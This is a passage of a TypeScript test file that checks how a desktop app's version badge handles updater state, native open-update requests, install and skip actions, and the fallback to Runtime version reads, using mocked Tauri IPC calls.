// @vitest-environment jsdom
import { readFileSync } from 'node:fs';
import { dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { StrictMode } from 'react';
import { act, cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { I18nextProvider } from 'react-i18next';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import i18n from '@/i18n';
import { VersionBadge } from './VersionBadge';
import { StatusContext } from '../context/StatusContext';
import {
  READY_SERVICE_READINESS,
  RESTARTING_SERVICE_READINESS,
  ServiceReadinessContext,
} from '../lib/useServiceReadiness';
import { DESKTOP_CLIENT_STATE_EVENT } from '../desktop/bridge';
import clientStates from '../desktop/__fixtures__/instance-client-v1/states.json';
// Copied from tests/fixtures/windows_pip_self_update.json on backend PR #4894.
import windowsPipFixture from './update/__fixtures__/windows_pip_self_update.json';
import type { DesktopRemoteUpdateResult, ProgramUpdateResult, UpdateControlResult, VersionInfo, UpgradeResult } from '../context/ApiContext';
import { ApiError } from '../lib/apiClient/transport';
import { scheduleUpgradeReload } from '../lib/upgradeReload';
import {
  DESKTOP_OPEN_UPDATES_EVENT,
  DESKTOP_UPDATE_STATE_EVENT,
  type DesktopUpdateState,
} from '../lib/desktopShell';

const api = vi.hoisted(() => ({
  getVersion: vi.fn<() => Promise<Partial<VersionInfo> & Pick<VersionInfo, 'current' | 'latest' | 'has_update'>>>(async () => ({ current: '9.9.9', latest: '10.0.0', has_update: true, managed_by: 'desktop' })),
  getConfig: vi.fn(async () => ({ update: { auto_update: true } })),
  mutateConfig: vi.fn(async () => ({})),
  requestDesktopUpdate: vi.fn<(...args: unknown[]) => Promise<DesktopRemoteUpdateResult>>(),
  doUpgrade: vi.fn<(...args: unknown[]) => Promise<UpgradeResult>>(async () => ({ ok: true, message: 'Upgrade successful', output: null, restarting: false })),
  requestUpdateControl: vi.fn<(...args: unknown[]) => Promise<UpdateControlResult>>(async () => ({ ok: true, request_id: 'control-1' })),
  requestProgramUpdate: vi.fn<(...args: unknown[]) => Promise<ProgramUpdateResult>>(async () => ({ ok: true, restart: {} })),
}));
const defaultDesktopInvoke = vi.hoisted(() => async (command: string): Promise<unknown> => {
  if (command === 'desktop_update_state') {
    return { phase: 'available', latest: '10.0.0', channel: 'stable', skippedVersion: null, interactive: true };
  }
  if (command === 'plugin:event|listen') return 1;
  return undefined;
});
// Execute the exact script included by the native shell, not a test copy of
// its acknowledgement or duplicate-delivery behavior.
const deliverNativeUpdateOpen = new Function(`return (${readFileSync(
  resolve(dirname(fileURLToPath(import.meta.url)), '../../../desktop/src-tauri/src/open_updates.js'), 'utf8',
)})`)() as (requestId: string, legacyFallback: boolean) => 'handled' | 'unhandled';

const desktopInvoke = vi.hoisted(() => vi.fn(defaultDesktopInvoke));
vi.mock('../context/ApiContext', () => ({ useApi: () => api }));
const authorization = vi.hoisted(() => ({ remote: true, capabilities: { can_manage_instance: true, is_instance_owner: true } }));
vi.mock('../context/InstanceAuthorizationContext', () => ({ useInstanceAuthorization: () => authorization }));
const viewport = vi.hoisted(() => ({ desktop: true }));
vi.mock('../lib/useIsDesktop', () => ({ useIsDesktop: () => viewport.desktop }));
// The page's request to the shell to present a view, past the unsaved-changes guard.
const presented = vi.hoisted(() => vi.fn());
vi.mock('../context/useUnsavedChangesActionGuard', () => ({
  useUnsavedChangesActionGuard: () => () => ({ runNavigation: (callback: () => void) => callback() }),
}));
vi.mock('../desktop/bridge', async (original) => ({
  ...(await original<typeof import('../desktop/bridge')>()),
  presentDesktopClient: presented,
}));

beforeEach(() => {
  viewport.desktop = true;
  authorization.capabilities.can_manage_instance = true;
  authorization.capabilities.is_instance_owner = true;
  api.getVersion.mockReset().mockResolvedValue({ current: '9.9.9', latest: '10.0.0', has_update: true, managed_by: 'desktop' });
  api.requestDesktopUpdate.mockReset().mockResolvedValue({ ok: true, request_id: 'request-1', delivery: 'prompt' });
  api.requestProgramUpdate.mockReset().mockResolvedValue({ ok: true, restart: {} });
});

afterEach(() => {
  // A page looks for its Avibe after a restart until it reloads; a test ends before that.
  scheduleUpgradeReload(() => undefined)();
  Object.defineProperty(document, 'visibilityState', { value: 'visible', configurable: true });
  vi.useRealTimers();
  cleanup();
  vi.clearAllMocks();
  vi.unstubAllGlobals();
  desktopInvoke.mockImplementation(defaultDesktopInvoke);
  delete (window as { __AVIBE_DESKTOP_SHELL__?: true }).__AVIBE_DESKTOP_SHELL__;
  delete (window as { __AVIBE_DESKTOP_VERSION__?: string }).__AVIBE_DESKTOP_VERSION__;
  delete window.__AVIBE_DESKTOP_UPDATES_DELIVERED__;
  delete (window as { __AVIBE_DESKTOP_UPDATES_HANDLED__?: boolean }).__AVIBE_DESKTOP_UPDATES_HANDLED__;
  delete (window as { __TAURI_INTERNALS__?: unknown }).__TAURI_INTERNALS__;
});

function renderInShell(
  appVersion: string,
  runtimeVersion: string,
  latest: string | null = null,
  withUpdater = false,
  versionOverride?: {
    current: string;
    latest: string | null;
    has_update: boolean;
    error?: string | null;
    managed_by?: 'desktop';
    remote_request?: VersionInfo['remote_request'];
  },
  strictMode = false,
) {
  Object.defineProperty(window, '__AVIBE_DESKTOP_SHELL__', { value: true, configurable: true });
  Object.defineProperty(window, '__AVIBE_DESKTOP_VERSION__', { value: appVersion, configurable: true });
  if (withUpdater) {
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: {
        invoke: desktopInvoke,
        transformCallback: () => 1,
      },
      configurable: true,
    });
  }
  api.getVersion.mockResolvedValueOnce(versionOverride ?? {
    current: runtimeVersion,
    latest,
    has_update: latest !== null,
    managed_by: 'desktop',
  });
  const badge = <I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>;
  return render(strictMode ? <StrictMode>{badge}</StrictMode> : badge);
}

async function openBrowserPopup(title: string) {
  render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
  const entry = await screen.findByTitle(title);
  fireEvent.click(entry);
  expect(await screen.findByRole('dialog')).toBeTruthy();
  return entry;
}

// A host that declares no updater actions offers no setting a browser could change.
function expectNoRuntimeControls() {
  const auto = screen.queryByRole('switch', { name: i18n.t('update.setting.autoUpdate') }) as HTMLButtonElement | null;
  expect(auto === null || auto.disabled).toBe(true);
  expect(api.mutateConfig).not.toHaveBeenCalled();
  expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull();
}

// A legitimate candidate refusal used to erase the only probe source forever.
// These exercise the real badge/bridge and native open-delivery script; lifecycle
// projections trigger a read but cannot supply updater authority themselves.
const localCompletion = { ...clientStates.signed_in, generation: 20, revision: 7 };
function publishClient(detail: unknown) {
  act(() => { window.dispatchEvent(new CustomEvent(DESKTOP_CLIENT_STATE_EVENT, { detail })); });
}
function enableClient() {
  vi.stubGlobal('__AVIBE_DESKTOP_CLIENT_VERSION__', 1);
  vi.stubGlobal('__AVIBE_DESKTOP_CLIENT_STATE__', localCompletion);
}
function deferredState() {
  let resolve!: (value: DesktopUpdateState) => void;
  let reject!: (error: Error) => void;
  const promise = new Promise<DesktopUpdateState>((yes, no) => { resolve = yes; reject = no; });
  return { promise, resolve, reject };
}
const admittedUpdate: DesktopUpdateState = { phase: 'current', latest: '3.2.2', channel: 'stable', skippedVersion: null, interactive: false };
const reads = () => desktopInvoke.mock.calls.filter(([command]) => command === 'desktop_update_state').length;
const readiness = () => desktopInvoke.mock.calls.filter(([command]) => command === 'desktop_update_panel_ready').length;

describe('desktop updater admission recovery', () => {
  it.each([false, true])('recovers after refusal on equal completion, read-only until retained open (StrictMode=%s)', async (strictMode) => {
    enableClient();
    let admitted = false;
    const receipts: string[] = [];
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        if (!admitted) throw new Error('untrusted_desktop_caller');
        return admittedUpdate;
      }
      if (command === 'desktop_update_panel_ready') receipts.push(deliverNativeUpdateOpen('recovery-open', false));
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.2', '3.2.2', null, true, undefined, strictMode);
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalled());
    expect(readiness()).toBe(0);
    expect(desktopInvoke).not.toHaveBeenCalledWith('plugin:event|listen', expect.anything());
    admitted = true;
    publishClient(localCompletion);
    await vi.waitFor(() => expect(readiness()).toBe(1));
    expect(receipts).toEqual(['handled']);
    expect(await screen.findByRole('dialog')).toBeTruthy();
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('plugin:event|listen', expect.anything()));
    await vi.waitFor(() => expect(desktopInvoke.mock.calls.filter(([c]) => c === 'desktop_update_check')).toHaveLength(1));
    expect(deliverNativeUpdateOpen('recovery-open', false)).toBe('handled');
    publishClient(localCompletion);
    await vi.waitFor(() => expect(reads()).toBeGreaterThanOrEqual(4));
    expect(readiness()).toBe(1);
    expect(desktopInvoke.mock.calls.filter(([c]) => c === 'desktop_update_check')).toHaveLength(1);
    for (const command of ['desktop_update_install', 'desktop_update_auto_update_set', 'desktop_update_prereleases_set']) expect(desktopInvoke).not.toHaveBeenCalledWith(command, expect.anything());
    expect(api.mutateConfig).not.toHaveBeenCalled();
  });

  it.each([false, true])('restores read-only snapshots and subscription fallback (plugin unavailable=%s)', async (pluginUnavailable) => {
    enableClient(); let admitted = false;
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        if (!admitted) throw new Error('untrusted_desktop_caller');
        return admittedUpdate;
      }
      if (command === 'plugin:event|listen' && pluginUnavailable) throw new Error('event plugin unavailable');
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.2', '3.2.2', null, true);
    let listener: ((event: unknown) => void) | undefined;
    const internals = (window as unknown as { __TAURI_INTERNALS__: { transformCallback: (callback: (event: unknown) => void) => number } }).__TAURI_INTERNALS__;
    internals.transformCallback = (callback) => { listener = callback; return 1; };
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalled());
    admitted = true; publishClient(localCompletion);
    await vi.waitFor(() => expect(readiness()).toBe(1));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('plugin:event|listen', expect.anything()));
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_check');
    if (!pluginUnavailable) act(() => listener?.({ payload: { ...admittedUpdate, phase: 'available', latest: '3.2.3' } }));
    fireEvent.click(screen.getByTitle('v3.2.2'));
    expect(await screen.findByText(i18n.t(pluginUnavailable ? 'update.status.current' : 'update.status.available'))).toBeTruthy();
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_check');
    expect(api.mutateConfig).not.toHaveBeenCalled();
  });

  it.each(['reject', 'resolve'] as const)('coalesces completion during an in-flight read (%s)', async (settle) => {
    enableClient(); const held = deferredState(); let count = 0;
    desktopInvoke.mockImplementation(async (command: string) => command === 'desktop_update_state'
      ? (++count === 1 ? held.promise : admittedUpdate) : defaultDesktopInvoke(command));
    renderInShell('3.2.2', '3.2.2', null, true);
    await vi.waitFor(() => expect(reads()).toBe(1));
    publishClient(localCompletion); publishClient(localCompletion);
    await act(async () => { if (settle === 'reject') held.reject(new Error('untrusted_desktop_caller')); else held.resolve(admittedUpdate); });
    await vi.waitFor(() => expect(reads()).toBe(2));
    await vi.waitFor(() => expect(readiness()).toBe(1));
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_check');
  });

  it.each([{ settle: 'reject', retirement: 'remote' }, { settle: 'resolve', retirement: 'remote' },
    { settle: 'reject', retirement: 'generation' }, { settle: 'resolve', retirement: 'generation' }] as const)('fences retired $settle after $retirement admission', async ({ settle, retirement }) => {
    enableClient(); const held = deferredState(); let count = 0;
    desktopInvoke.mockImplementation(async (command: string) => command === 'desktop_update_state'
      ? (++count === 1 ? held.promise : admittedUpdate) : defaultDesktopInvoke(command));
    const mounted = renderInShell('3.2.2', '3.2.2', null, true);
    await vi.waitFor(() => expect(reads()).toBe(1));
    const away = { ...localCompletion, revision: 8, connection: { ...localCompletion.connection,
      committed: { kind: 'remote', name: 'Remote', instance_id: 'remote', canonical_origin: 'https://remote.example' } } };
    if (retirement === 'remote') publishClient(away);
    publishClient({ ...localCompletion, generation: retirement === 'generation' ? 21 : 20, revision: 9 });
    await vi.waitFor(() => expect(readiness()).toBe(1));
    await act(async () => { if (settle === 'reject') held.reject(new Error('retired')); else held.resolve({ ...admittedUpdate, phase: 'available', latest: '99.0.0' }); });
    expect(readiness()).toBe(1);
    expect(screen.queryByText('99.0.0')).toBeNull();
    const event = new Event(DESKTOP_OPEN_UPDATES_EVENT, { cancelable: true });
    act(() => { window.dispatchEvent(event); });
    expect(event.defaultPrevented).toBe(true);
    mounted.unmount();
    const before = reads(); publishClient({ ...localCompletion, revision: 10 });
    expect(reads()).toBe(before);
  });

  it('ignores malformed, stale, embedded and remote projections without granting actions', async () => {
    enableClient();
    desktopInvoke.mockImplementation(async (command: string) => { if (command === 'desktop_update_state') throw new Error('untrusted_desktop_caller'); return defaultDesktopInvoke(command); });
    renderInShell('3.2.2', '3.2.2', null, true);
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalled());
    const before = reads();
    for (const detail of [null, {}, { ...localCompletion, version: 2 }, { ...localCompletion, revision: 6 }, { ...localCompletion, generation: 19, revision: 999 }]) publishClient(detail);
    const original = window;
    vi.stubGlobal('window', new Proxy(original, { get(target, key) { if (key === 'top') return {}; const value = Reflect.get(target, key, target); return typeof value === 'function' ? value.bind(target) : value; } }));
    publishClient(localCompletion); vi.unstubAllGlobals(); enableClient();
    publishClient({ ...localCompletion, revision: 8, connection: { ...localCompletion.connection, committed: { kind: 'remote' } } });
    await act(async () => {});
    expect(reads()).toBe(before); expect(readiness()).toBe(0);
    const event = new Event(DESKTOP_OPEN_UPDATES_EVENT, { cancelable: true }); window.dispatchEvent(event);
    expect(event.defaultPrevented).toBe(false);
  });
});

describe('desktop version ownership', () => {
  it('uses the stamped app version and never starts the Python updater', async () => {
    renderInShell('3.1.2-rc.15', '3.1.2rc15');
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledOnce());
    const entry = screen.getByTitle('v3.1.2-rc.15');
    expect(entry.className).not.toContain('text-gold-ink');
    expect(api.getConfig).not.toHaveBeenCalled();
    expect(screen.queryByRole('dialog')).toBeNull();
  });

  it('shows the yellow badge in the desktop shell when the app reports an update', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3');
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledOnce());
    const entry = await screen.findByTitle('v3.2.2-rc.13');
    expect(entry.className).toContain('text-gold-ink');
    expect(entry.querySelector('.animate-pulse')).toBeTruthy();
    expect(screen.queryByRole('dialog')).toBeNull();
  });

  it('prefers native available state over a Runtime version error', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', null, true, {
      current: '3.2.2rc13',
      latest: null,
      has_update: false,
      error: 'PyPI unavailable',
      managed_by: 'desktop',
    });
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    expect(await screen.findByText(
      i18n.t('update.status.available'),
    )).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull();
  });

  it('prefers native current state over a Runtime version error', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return { phase: 'current', latest: '3.2.2', channel: 'stable', skippedVersion: null, interactive: false };
      }
      if (command === 'plugin:event|listen') return 1;
      return undefined;
    });
    renderInShell('3.2.2-rc.13', '3.2.2rc13', null, true, {
      current: '3.2.2rc13',
      latest: null,
      has_update: false,
      error: 'PyPI unavailable',
      managed_by: 'desktop',
    });
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    expect(await screen.findByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull();
  });

  it('opens the Web popover in the desktop shell instead of navigating to the update deep link', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3');
    const entry = await screen.findByTitle('v3.2.2-rc.13');
    const currentUrl = window.location.href;
    fireEvent.click(entry);
    expect(await screen.findByRole('dialog')).toBeTruthy();
    expect(window.location.href).toBe(currentUrl);
  });

  it('acknowledges the native open request when the desktop updater IPC is available', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3', true);
    await screen.findByTitle('v3.2.2-rc.13');
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_state'));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith(
      'plugin:event|listen',
      expect.objectContaining({
        event: DESKTOP_UPDATE_STATE_EVENT,
        target: { kind: 'Any' },
        handler: 1,
      }),
    ));
    const event = new Event(DESKTOP_OPEN_UPDATES_EVENT, { cancelable: true });
    expect(window.dispatchEvent(event)).toBe(false);
    expect(await screen.findByRole('dialog')).toBeTruthy();
    expect(window.__AVIBE_DESKTOP_UPDATES_HANDLED__).toBe(true);
  });

  it.each([false, true])('delivers an earlier request once after listener and updater readiness (StrictMode=%s)', async (strictMode) => {
    let resolveState!: (state: DesktopUpdateState) => void;
    const state = new Promise<DesktopUpdateState>((resolve) => { resolveState = resolve; });
    const receipts: string[] = [];
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') return state;
      if (command === 'desktop_update_panel_ready') {
        // The transport delivers the retained request; the real shipped script
        // and component decide whether it was consumed.
        receipts.push(deliverNativeUpdateOpen('1', false));
        return undefined;
      }
      return defaultDesktopInvoke(command);
    });

    expect(deliverNativeUpdateOpen('1', false)).toBe('unhandled');
    renderInShell('3.2.2', '3.2.2', null, true, undefined, strictMode);
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_state'));
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_panel_ready');
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(deliverNativeUpdateOpen('1', false)).toBe('unhandled');
    expect(window.__AVIBE_DESKTOP_UPDATES_DELIVERED__).toBeUndefined();

    await act(async () => resolveState({
      phase: 'available', latest: '3.2.3', channel: 'stable', skippedVersion: null, interactive: false,
    }));
    expect(await screen.findByRole('dialog')).toBeTruthy();
    expect(receipts).toEqual(['handled']);
    await vi.waitFor(() => expect(desktopInvoke.mock.calls.filter(([command]) => command === 'desktop_update_check')).toHaveLength(1));

    // Another readiness signal can arrive before the native eval callback
    // clears its slot. It acknowledges the same id without a second UI action.
    await act(async () => { await desktopInvoke('desktop_update_panel_ready'); });
    expect(receipts).toEqual(['handled', 'handled']);
    expect(desktopInvoke.mock.calls.filter(([command]) => command === 'desktop_update_check')).toHaveLength(1);
    expect(window.__AVIBE_DESKTOP_UPDATES_DELIVERED__).toBe('1');
  });

  it('does not claim a pending open through a stale updater probe after unmount', async () => {
    let resolveState!: (state: DesktopUpdateState) => void;
    const state = new Promise<DesktopUpdateState>((resolve) => { resolveState = resolve; });
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') return state;
      if (command === 'desktop_update_panel_ready') {
        expect(deliverNativeUpdateOpen('2', false)).toBe('handled');
        return undefined;
      }
      return defaultDesktopInvoke(command);
    });
    const mounted = renderInShell('3.2.2', '3.2.2', null, true);
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_state'));
    mounted.unmount();
    await act(async () => resolveState({
      phase: 'current', latest: null, channel: 'stable', skippedVersion: null, interactive: false,
    }));
    expect(desktopInvoke).not.toHaveBeenCalledWith('desktop_update_panel_ready');
    expect(window.__AVIBE_DESKTOP_UPDATES_DELIVERED__).toBeUndefined();
    renderInShell('3.2.2', '3.2.2', null, true);
    expect(await screen.findByRole('dialog')).toBeTruthy();
    expect(window.__AVIBE_DESKTOP_UPDATES_DELIVERED__).toBe('2');
  });

  it('keeps legacy event handling when an older shell lacks the readiness command', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_panel_ready') throw new Error('unknown command');
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.2', '3.2.2', null, true);
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_panel_ready'));
    expect(screen.queryByRole('dialog')).toBeNull();
    fireEvent(window, new Event(DESKTOP_OPEN_UPDATES_EVENT, { cancelable: true }));
    expect(await screen.findByRole('dialog')).toBeTruthy();
    expect(window.__AVIBE_DESKTOP_UPDATES_HANDLED__).toBe(true);
  });

  it('deduplicates a legacy listener receipt but never marks an unhandled request delivered', () => {
    expect(deliverNativeUpdateOpen('3', false)).toBe('unhandled');
    expect(window.__AVIBE_DESKTOP_UPDATES_DELIVERED__).toBeUndefined();
    const legacy = vi.fn((event: Event) => {
      window.__AVIBE_DESKTOP_UPDATES_HANDLED__ = true;
      event.preventDefault();
    });
    window.addEventListener(DESKTOP_OPEN_UPDATES_EVENT, legacy);
    try {
      expect(deliverNativeUpdateOpen('3', false)).toBe('handled');
      expect(deliverNativeUpdateOpen('3', false)).toBe('handled');
      expect(legacy).toHaveBeenCalledOnce();
      expect(deliverNativeUpdateOpen('4', false)).toBe('handled');
      expect(deliverNativeUpdateOpen('3', false)).toBe('handled');
      expect(legacy).toHaveBeenCalledTimes(2);
      expect(window.__AVIBE_DESKTOP_UPDATES_DELIVERED__).toBe('4');
    } finally {
      window.removeEventListener(DESKTOP_OPEN_UPDATES_EVENT, legacy);
    }
  });

  it('registers the native updater state listener for every event target', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3', true);
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith(
      'plugin:event|listen',
      expect.objectContaining({
        event: DESKTOP_UPDATE_STATE_EVENT,
        target: { kind: 'Any' },
        handler: 1,
      }),
    ));
  });

  it('uses the desktop updater IPC for install and never calls the Runtime upgrade API', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3', true);
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_install', { targetVersion: '10.0.0' }));
    expect(api.doUpgrade).not.toHaveBeenCalled();
  });

  it('does not turn a rejected desktop install request into an install failure', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_install') throw new Error('update_unavailable');
      return defaultDesktopInvoke(command);
    });
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3', true);
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_install', { targetVersion: '10.0.0' }));
    expect(screen.queryByText(i18n.t('update.failure.install.title'))).toBeNull();
  });

  it('persists Skip this version through the desktop updater IPC', async () => {
    renderInShell('3.2.2-rc.13', '3.2.2rc13', '3.2.3', true);
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('dashboard.skipUpdate') }));
    await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_skip'));
    expect(api.doUpgrade).not.toHaveBeenCalled();
    await vi.waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
  });

  it('shows a previously skipped release as available in the unified panel', async () => {
    const state = {
      phase: 'available',
      latest: '3.2.3',
      channel: 'stable',
      skippedVersion: '3.2.3',
      interactive: false,
    };
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') return state;
      return undefined;
    });
    renderInShell('3.2.2-rc.13', '3.2.2rc13', null, true, {
      current: '3.2.2rc13',
      latest: null,
      has_update: false,
      managed_by: 'desktop',
    });

    const entry = await screen.findByTitle('v3.2.2-rc.13');
    await vi.waitFor(() => expect(entry.className).toContain('text-gold-ink'));

    fireEvent.click(entry);
    expect(await screen.findByText(i18n.t('update.status.available'))).toBeTruthy();
  });

  it('falls back to Runtime version reads when an older shell lacks the updater command', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') throw new Error('unknown command');
      return undefined;
    });
    renderInShell('3.2.2-rc.13', '3.2.2rc13', null, true, {
      current: '3.2.2rc13',
      latest: '3.2.3',
      has_update: true,
      managed_by: 'desktop',
    });

    const entry = await screen.findByTitle('v3.2.2-rc.13');
    await vi.waitFor(() => expect(entry.className).toContain('text-gold-ink'));
    expect(api.getVersion).toHaveBeenCalledWith({ cache: false });
    fireEvent.click(entry);
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
  });

  it('treats a script-adopted Runtime without managed_by as standalone in the desktop shell', async () => {
    api.getConfig.mockResolvedValueOnce({ update: { auto_update: true, prereleases: false } });
    api.getVersion.mockResolvedValue({
      current: '3.2.12rc5',
      latest: '3.2.12rc6',
      has_update: true,
    });
    renderInShell('3.2.12-rc.5', '3.2.12rc5', null, true, {
      current: '3.2.12rc5',
      latest: '3.2.12rc6',
      has_update: true,
    });

    const entry = await screen.findByTitle('v3.2.12-rc.5');
    await vi.waitFor(() => expect(entry.className).toContain('text-gold-ink'));
    expect(entry.querySelector('.animate-pulse')).toBeTruthy();

    fireEvent.click(entry);
    expect(await screen.findByRole('dialog')).toBeTruthy();
    expect(await screen.findByText('3.2.12rc6')).toBeTruthy();
    expect(screen.queryByText('10.0.0')).toBeNull();
    expect(screen.queryByRole('button', { name: i18n.t('dashboard.skipUpdate') })).toBeNull();

    // Runtime switches mutate service config, never the desktop app updater.
    const autoSwitch = await screen.findByRole('switch', { name: i18n.t('update.setting.autoUpdate') });
    expect(autoSwitch.getAttribute('aria-checked')).toBe('true');
    fireEvent.click(autoSwitch);
    await vi.waitFor(() => expect(api.mutateConfig).toHaveBeenCalledWith([
      { kind: 'set', path: ['update', 'auto_update'], value: false },
    ]));
    await vi.waitFor(() => expect(autoSwitch.getAttribute('aria-checked')).toBe('false'));

    const preSwitch = screen.getByRole('switch', { name: i18n.t('update.setting.prereleases') }) as HTMLButtonElement;
    expect(preSwitch.getAttribute('aria-checked')).toBe('false');
    await vi.waitFor(() => expect(preSwitch.disabled).toBe(false));
    fireEvent.click(preSwitch);
    await vi.waitFor(() => expect(api.mutateConfig).toHaveBeenCalledWith([
      { kind: 'set', path: ['update', 'prereleases'], value: true },
    ]));
    await vi.waitFor(() => expect(api.requestUpdateControl).toHaveBeenCalledWith('check'));

    // Update calls the service upgrade endpoint, never desktop_update_install.
    const updateButton = await screen.findByRole('button', { name: i18n.t('update.action.update') }) as HTMLButtonElement;
    await vi.waitFor(() => expect(updateButton.disabled).toBe(false));
    fireEvent.click(updateButton);
    await vi.waitFor(() => expect(api.doUpgrade).toHaveBeenCalledExactlyOnceWith({
      confirmInterrupt: true,
      targetVersion: '3.2.12rc6',
    }));

    // Avibe.app's own menu open request stays unhandled by the badge so the shell keeps its native updater path.
    const menuEvent = new Event(DESKTOP_OPEN_UPDATES_EVENT, { cancelable: true });
    expect(window.dispatchEvent(menuEvent)).toBe(true);
    expect(window.__AVIBE_DESKTOP_UPDATES_HANDLED__).toBeUndefined();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
    expect(desktopInvoke).not.toHaveBeenCalledWith('plugin:event|listen', expect.anything());
  });

  it('keeps the skew tooltip and up-to-date service status when a script-adopted Runtime has no update', async () => {
    renderInShell('3.2.12-rc.6', '3.2.12rc5', null, true, {
      current: '3.2.12rc5',
      latest: '3.2.12rc5',
      has_update: false,
    });

    const entry = await screen.findByTitle(
      i18n.t('dashboard.runtimeVersionSkew', { app: '3.2.12-rc.6', runtime: '3.2.12rc5' }),
    );
    expect(entry.textContent).toBe('v3.2.12rc5');
    expect(entry.className).toContain('text-gold-ink');
    expect(entry.querySelector('.animate-pulse')).toBeNull();

    fireEvent.click(entry);
    expect(await screen.findByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByText('10.0.0')).toBeNull();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
  });

  it.each(['standalone', 'desktop'] as const)('fails closed while versionInfo is loading in the desktop shell before settling as %s', async (mode) => {
    let resolveVersion!: (info: Partial<VersionInfo> & Pick<VersionInfo, 'current' | 'latest' | 'has_update'>) => void;
    api.getVersion.mockImplementationOnce(() => new Promise((resolve) => { resolveVersion = resolve; }));
    Object.defineProperty(window, '__AVIBE_DESKTOP_SHELL__', { value: true, configurable: true });
    Object.defineProperty(window, '__AVIBE_DESKTOP_VERSION__', { value: '3.2.12-rc.5', configurable: true });
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: { invoke: desktopInvoke, transformCallback: () => 1 },
      configurable: true,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(() => new Promise((resolve) => setTimeout(resolve, 0)));

    // Before /api/version answers: stamped version is shown without an update dot, and clicking opens Checking with no actions.
    const entry = screen.getByTitle('v3.2.12-rc.5');
    expect(entry.className).not.toContain('text-gold-ink');
    expect(entry.querySelector('.animate-pulse')).toBeNull();
    expect(api.getConfig).not.toHaveBeenCalled();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);

    fireEvent.click(entry);
    expect(await screen.findByText(i18n.t('update.status.checking'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
